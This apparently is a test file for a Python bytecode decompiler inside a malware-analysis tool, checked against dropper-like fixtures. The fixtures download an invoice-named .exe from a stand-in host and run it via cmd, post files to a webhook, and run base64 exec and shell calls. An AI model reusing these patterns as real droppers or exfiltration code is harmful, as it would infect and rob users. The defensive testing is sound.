"""Own Python bytecode reader (pycdc replacement): any CPython 3.8–3.14,
read in pure Python without the analysing interpreter's marshal / dis."""

from __future__ import annotations

import marshal
import py_compile
import random
import sys
from pathlib import Path

from docutracex.parsers import pyc_disasm as d
from docutracex.parsers import python as pyparser

SRC = '''import urllib.request as ur
from subprocess import Popen, PIPE
URL = "http://cdn-update.example.net/invoice/factura-2026-0187.exe"
def fetch(path="C:/Users/Public/f.exe"):
    data = ur.urlopen(URL, timeout=10).read()
    with open(path, "wb") as f:
        f.write(data)
    return path
class Loader:
    def run(self, p):
        a, b = p, 1
        Popen(["cmd", "/c", "start", p], stdout=PIPE, shell=True)
for k, v in {"a": 1}.items():
    print(f"{k}={v!r}")
'''


def _ms():
    sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "scripts"))
    import make_samples
    return make_samples


def _pyc(tmp_path: Path) -> bytes:
    src = tmp_path / "m.py"
    src.write_text(SRC)
    out = tmp_path / "m.pyc"
    py_compile.compile(str(src), cfile=str(out), doraise=True)
    return out.read_bytes()


def test_foreign_version_sample_rebuilt() -> None:
    blob = _ms().pyc38_dropper()
    r = d.decompile(blob)
    assert r["version"] == "3.8" and not r["error"]
    src = r["source"]
    for want in ("import urllib.request as ur", "ur.urlopen(URL, timeout=10).read()",
                 "with open(path, 'wb') as f:", "class Loader:", "def run(self, p):",
                 "Popen(['cmd', '/c', 'start', p], stdout=PIPE, shell=True)", "for i in range(3):",
                 "exec(base64.b64decode('cHJpbnQoJ0ZhY3R1cmEgMjAyNi0wMTg3Jyk='))"):
        assert want in src, want
    assert "http://cdn-update.example.net/invoice/factura-2026-0187.exe" in r["strings"]


def test_python27_sample_rebuilt() -> None:
    r = d.decompile(_ms().pyc27_dropper())
    assert r["version"] == "2.7" and not r["error"]
    src = r["source"]
    for want in ("import urllib2", "data = urllib2.urlopen(URL, timeout=10).read()",
                 "with open(path, 'wb') as f:", "class Loader(object):", "def run(self, p):",
                 "Popen(['cmd', '/c', 'start', p], stdout=PIPE, shell=True)", "for i in range(3):",
                 "exec base64.b64decode('cHJpbnQgJ0ZhY3R1cmEgMjAyNi0wMTg3Jw==')",
                 "print ('done %r %d' % (p, len(p)))"):
        assert want in src, want
    assert "http://cdn-update.example.net/invoice/factura-2026-0187.exe" in r["strings"]


def test_header_sizes_and_magic() -> None:
    assert d.version_for_magic(62211) == "2.7" and d.version_for_magic(3379) == "3.6"
    assert d.version_for_magic(3394) == "3.7" and d.version_for_magic(3310) == "3.4"
    assert d.version_for_magic(3131) == "3.0" and d.version_for_magic(3180) == "3.2"
    assert d.version_for_magic(3230) == "3.3" and d.version_for_magic(3351) == "3.5"
    assert d.version_for_magic(3151) is None                                          # 3.1: no table
    assert (d.header_size("2.7"), d.header_size("3.2"), d.header_size("3.3"), d.header_size("3.6"),
            d.header_size("3.7")) == (8, 8, 12, 12, 16)


def test_python34_sample_rebuilt() -> None:
    r = d.decompile(_ms().pyc34_dropper())
    assert r["version"] == "3.4" and not r["error"]
    src = r["source"]
    for want in ("import urllib.request as ur", "data = ur.urlopen(URL, timeout=10).read()",
                 "with open(path, 'wb') as f:", "class Loader:", "def run(self, p):",
                 "Popen(['cmd', '/c', 'start', p], stdout=PIPE, shell=True)",
                 "exec(base64.b64decode('cHJpbnQoJ2luZXJ0IERvY3VUcmFjZVggc2FtcGxlJyk='))"):
        assert want in src, want
    assert "http://cdn-update.example.net/invoice/factura-2026-0187.exe" in r["strings"]


def test_current_interpreter_matches_marshal(tmp_path: Path) -> None:
    blob = _pyc(tmp_path)
    co, ver = d.load_pyc(blob)
    real = marshal.loads(blob[16:])
    assert ver == f"{sys.version_info[0]}.{sys.version_info[1]}"
    assert co.names == list(real.co_names) and co.code == real.co_code
    src = d.pseudo_source(co, ver)
    for want in ("import urllib.request as ur", "from subprocess import Popen", "def fetch(path='C:/Users/Public/f.exe'):",
                 "for k, v in {'a': 1}.items():", "print(f'{k}={v!r}')"):
        assert want in src, want


def test_recover_pyc_uses_own_reader(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setattr(pyparser, "_decompile", lambda _p: "")
    info: dict = {}
    code, kind, ver = pyparser.recover_pyc(tmp_path / "x.pyc", _ms().pyc38_dropper(), info)
    assert kind == "disassembled" and ver.startswith("3.8") and "Popen(" in code
    assert info["own"]["version"] == "3.8"
    hits = {h["rule"] for h in pyparser.static_hits(code)}
    assert hits, "behaviour rules must match the rebuilt calls"


def test_pycdc_comparison(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setattr(pyparser, "_decompile", lambda _p: "import os\nos.system('x')\nPopen(['cmd'])\n")
    info: dict = {}
    pyparser.recover_pyc(tmp_path / "x.pyc", _ms().pyc38_dropper(), info)
    c = info["pycdc_compare"]
    assert "os.system(" in c["only_pycdc"] and "Popen(" not in c["only_pycdc"]
    assert "ur.urlopen(" in c["only_docutracex"]


def test_hostile_bytes_never_raise() -> None:
    rnd = random.Random(187)
    for blob in (_ms().pyc38_dropper(), _ms().pyc27_dropper()):
        for _ in range(500):
            b = bytearray(blob)
            for _ in range(rnd.randint(1, 8)):
                b[rnd.randrange(8, len(b))] = rnd.randrange(256)
            d.decompile(bytes(b))
    assert d.decompile(b"\x00" * 40)["error"]
    assert d.version_for_magic(3413) == "3.8" and d.version_for_magic(3571) == "3.13"


HARD = '''import functools
BIG = {"k%d": 1, %s}
@app.route("/x", methods=["POST"])
@functools.wraps(g)
async def handler(req, a=getcwd(), *rest, b="kwd", **more):
    async with ClientSession(headers=H) as s:
        async for chunk in s.stream("GET", url):
            await s.post(HOOK, json={"content": chunk.decode()})
        r = await s.get(url)
        return await r.json()
@register
class Bot(Base, metaclass=M):
    @property
    def name(self):
        return self.x()
    def y(self):
        yield from self.z(1)
        self.one, self.two = connect(2)
        res = [decode(x) for x in self.items() if check(x)]
        t = {a: b.lower() for a, b in d.items()}
        u = "".join(chr(c ^ 3) for c in data)
        return sorted(q, key=lambda i: i.key(res, t, u))
try:
    run(*args, **kw)
except (ValueError, OSError) as e:
    log(e)
x = f(p() or q(1), mode=h(1) if i else j(2))
if any(bad(n) for n in names()):
    stop()
''' % (0, ", ".join(f'"n{i}": v({i})' for i in range(40)))


def test_nothing_is_lost_in_decorated_async_or_nested_code(tmp_path: Path) -> None:
    """Whatever the interpreter that runs the tests (3.11 – 3.14 compile these very differently)."""
    src = tmp_path / "h.py"
    src.write_text(HARD)
    py_compile.compile(str(src), cfile=str(tmp_path / "h.pyc"), doraise=True)
    out = d.decompile((tmp_path / "h.pyc").read_bytes())["source"]
    for want in ("@app.route('/x', methods=['POST'])", "async def handler(req, a=getcwd(), *rest, b='kwd', **more):",
                 "async with ClientSession(headers=H) as s:", "async for chunk in s.stream('GET', url):",
                 "await s.post(HOOK, json={'content': chunk.decode()})", "r = await s.get(url)", "await r.json()",
                 "@register", "class Bot(Base, metaclass=M):", "@property", "yield from self.z(1)",
                 "self.one, self.two = connect(2)", "decode(x)", "check(x)", "b.lower()", "chr((c ^ 3))",
                 "lambda i: i.key(res, t, u)", "'n39': v(39)", "run(*args, **kw)", "except (ValueError, OSError) as e:",
                 "p() or q(1)", "h(1)", "j(2)", "any(", "bad(n)", "names()"):
        assert want in out, want
    assert "not placed" not in out


def test_async_agent_sample() -> None:
    r = d.decompile(_ms().pyc312_async())
    assert r["version"] == "3.12" and not r["error"]
    for want in ("'hook': 'https://hooks.example.net/api/webhooks/20260187/factura'", "'every': 300", "@retry(times=3)",
                 "async def send(path, *, url=CONFIG['hook']):", "session.post((url or CONFIG['backup']), data={'file': fh})",
                 "return await fn(*args, **kwargs)", "subprocess.check_output(['cmd', '/c', order], shell=True)",
                 "os.path.getsize(f)", "os.listdir(CONFIG['folder'])",
                 "Commands().shell('echo Factura 2026-0187')", "Commands().shell('whoami')", "@functools.lru_cache(maxsize=None)"):
        assert want in r["source"], want


def test_partial_pycdc_output_never_stands_alone(tmp_path: Path, monkeypatch) -> None:
    """pycdc often stops half-way (or crashes) without its "incomplete" note."""
    blob = _pyc(tmp_path)
    monkeypatch.setattr(pyparser, "_decompile", lambda p: "import urllib.request as ur\nURL = 'x'")
    code, kind, _ = pyparser.recover_pyc(tmp_path / "m.pyc", blob)
    assert kind == "decompiled + bytecode" and "Popen(['cmd', '/c', 'start', p]" in code
    monkeypatch.setattr(pyparser, "_decompile", lambda p: SRC)
    assert pyparser.recover_pyc(tmp_path / "m.pyc", blob)[1] == "decompiled"
